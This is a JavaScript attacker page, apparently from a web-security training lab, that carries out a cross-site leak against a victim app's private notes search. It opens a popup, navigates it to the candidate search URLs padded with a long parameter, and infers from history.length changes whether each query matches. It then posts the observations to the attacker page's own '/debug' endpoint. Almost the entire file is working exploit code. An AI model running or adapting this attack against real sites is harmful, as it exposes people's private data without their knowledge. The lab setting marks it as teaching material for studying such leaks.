const form = document.querySelector('#observationForm');
const formError = document.querySelector('#formError');
const result = document.querySelector('#result');
const victimEndpointsInput = document.querySelector('#victimEndpoints');
const observationRows = document.querySelector('#observationRows');
const runButtons = document.querySelectorAll('button[name="runCount"]');

const DEFAULT_REPEAT_COUNT = 1;
const EXTENDED_REPEAT_COUNT = 5;
const NAVIGATION_WAIT_MS = 700;
const RETURN_WAIT_MS = 250;
const NAV_COMPONENT_LENGTH = 520;
const CANNOT_READ = ['response body', 'response headers', 'HTTP status', 'ETag', 'Content-Length'];
const CANNOT_OBSERVE = ['response body', 'response headers', 'HTTP status', 'ETag', 'Content-Length'];
let measurementWindow = null;

function wait(ms) {
  return new Promise((resolve) => window.setTimeout(resolve, ms));
}

function victimOrigin() {
  const origin = new URL(window.location.origin);
  if (origin.port === '5106') {
    origin.port = '5006';
  } else if (origin.port === '8081') {
    origin.port = '8080';
  }
  return origin.origin;
}

function readHistoryLength(popup) {
  try {
    return popup.history.length;
  } catch {
    return null;
  }
}

function openMeasurementWindow() {
  if (!measurementWindow || measurementWindow.closed) {
    measurementWindow = window.open('about:blank', 'lab06_measure_window', 'popup,width=520,height=420');
  } else {
    measurementWindow.focus();
  }
  return measurementWindow;
}

function routeWithNavigationComponent(endpoint) {
  const url = new URL(endpoint, victimOrigin());
  url.searchParams.set('nav', 'n'.repeat(NAV_COMPONENT_LENGTH));
  return `${url.pathname}${url.search}`;
}

function measurementReturnUrl({ endpoint, phase, run }) {
  const url = new URL('/measure.html', window.location.origin);
  url.searchParams.set('phase', phase);
  url.searchParams.set('run', String(run));
  url.searchParams.set('route', endpoint);
  url.searchParams.set('t', String(Date.now()));
  return url.href;
}

async function navigateAndWait(target, url, delayMs) {
  target.location.href = url;
  await wait(delayMs);
}

function readVictimEndpoints() {
  const endpoints = victimEndpointsInput.value
    .split(/\r?\n/)
    .map((line) => line.trim())
    .filter(Boolean);

  if (endpoints.length === 0) {
    throw new Error('Enter at least one concrete victim path.');
  }
  if (endpoints.length > 8) {
    throw new Error('Use a small bounded candidate set.');
  }
  for (const endpoint of endpoints) {
    if (!endpoint.startsWith('/')) {
      throw new Error('Each victim path must start with /.');
    }
    if (endpoint.includes('{') || endpoint.includes('}')) {
      throw new Error('Enter encoded concrete paths, not placeholder text.');
    }
    if (!endpoint.startsWith('/me/notes/search?')) {
      throw new Error('Use private notes search paths copied from the victim app.');
    }
  }
  return endpoints;
}

function renderObservationRows(observations) {
  observationRows.replaceChildren();
  observations.forEach((observation) => {
    const row = document.createElement('tr');
    const routeCell = document.createElement('td');
    const runCell = document.createElement('td');
    const initialCell = document.createElement('td');
    const finalCell = document.createElement('td');
    const deltaCell = document.createElement('td');
    const outcomeCell = document.createElement('td');
    const elapsedCell = document.createElement('td');

    routeCell.textContent = observation.victimRoute;
    runCell.textContent = String(observation.run);
    initialCell.textContent = observation.initialHistoryLength === null ? 'unavailable' : String(observation.initialHistoryLength);
    finalCell.textContent = observation.finalHistoryLength === null ? 'unavailable' : String(observation.finalHistoryLength);
    deltaCell.textContent = observation.historyDelta === null ? 'unavailable' : String(observation.historyDelta);
    outcomeCell.textContent = observation.navigationOutcome;
    elapsedCell.textContent = String(Math.round(observation.elapsedMs));

    row.append(routeCell, runCell, initialCell, finalCell, deltaCell, outcomeCell, elapsedCell);
    observationRows.append(row);
  });
}

async function measureRoute({ endpoint, measurementTarget, run }) {
  const startedAt = performance.now();
  if (!measurementTarget || measurementTarget.closed) {
    return {
      elapsedMs: performance.now() - startedAt,
      finalHistoryLength: null,
      historyDelta: null,
      initialHistoryLength: null,
      navigationOutcome: 'window blocked',
      run,
      victimRoute: endpoint,
    };
  }

  const measuredEndpoint = routeWithNavigationComponent(endpoint);
  const url = `${victimOrigin()}${measuredEndpoint}`;
  let initialHistoryLength = null;
  let finalHistoryLength = null;
  let navigationOutcome = 'measured';

  try {
    await navigateAndWait(measurementTarget, url, NAVIGATION_WAIT_MS);
    await navigateAndWait(measurementTarget, measurementReturnUrl({ endpoint, phase: 'initial', run }), RETURN_WAIT_MS);
    initialHistoryLength = readHistoryLength(measurementTarget);

    await navigateAndWait(measurementTarget, url, NAVIGATION_WAIT_MS);
    await navigateAndWait(measurementTarget, measurementReturnUrl({ endpoint, phase: 'final', run }), RETURN_WAIT_MS);
    finalHistoryLength = readHistoryLength(measurementTarget);
  } catch {
    navigationOutcome = 'measurement interrupted';
  }

  const historyDelta = initialHistoryLength === null || finalHistoryLength === null
    ? null
    : finalHistoryLength - initialHistoryLength;

  return {
    elapsedMs: performance.now() - startedAt,
    finalHistoryLength,
    historyDelta,
    initialHistoryLength,
    navigationOutcome,
    run,
    victimRoute: endpoint,
  };
}

async function record(observation) {
  await fetch('/debug', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(observation),
  });
}

async function runObservations({ endpoints, measurementTarget, repeatCount }) {
  const observations = [];
  for (const endpoint of endpoints) {
    for (let run = 1; run <= repeatCount; run += 1) {
      const observation = await measureRoute({ endpoint, measurementTarget, run });
      observations.push(observation);
      renderObservationRows(observations);
    }
  }
  return observations;
}

function setRunningState(isRunning) {
  runButtons.forEach((button) => {
    button.disabled = isRunning;
  });
  victimEndpointsInput.disabled = isRunning;
}

function selectedRepeatCount(submitter) {
  const requested = Number.parseInt(submitter?.value || String(DEFAULT_REPEAT_COUNT), 10);
  return requested === EXTENDED_REPEAT_COUNT ? EXTENDED_REPEAT_COUNT : DEFAULT_REPEAT_COUNT;
}

form.addEventListener('submit', async (event) => {
  event.preventDefault();
  observationRows.replaceChildren();
  formError.hidden = true;
  formError.textContent = '';
  result.textContent = '';

  let endpoints;
  try {
    endpoints = readVictimEndpoints();
  } catch (error) {
    formError.textContent = error.message;
    formError.hidden = false;
    return;
  }

  const repeatCount = selectedRepeatCount(event.submitter);
  const measurementTarget = openMeasurementWindow();
  if (!measurementTarget) {
    formError.textContent = 'The measurement window was blocked. Allow popups for this attacker origin, then run again.';
    formError.hidden = false;
    return;
  }

  setRunningState(true);
  let observations = [];
  try {
    observations = await runObservations({ endpoints, measurementTarget, repeatCount });
  } catch (error) {
    formError.textContent = error.message || 'Measurement interrupted.';
    formError.hidden = false;
    return;
  } finally {
    setRunningState(false);
  }
  const output = {
    cannotObserve: CANNOT_OBSERVE,
    cannotRead: CANNOT_READ,
    observations,
    repeatCount,
    victimRoutes: endpoints,
  };
  result.textContent = JSON.stringify(output, null, 2);
  await record(output);
});
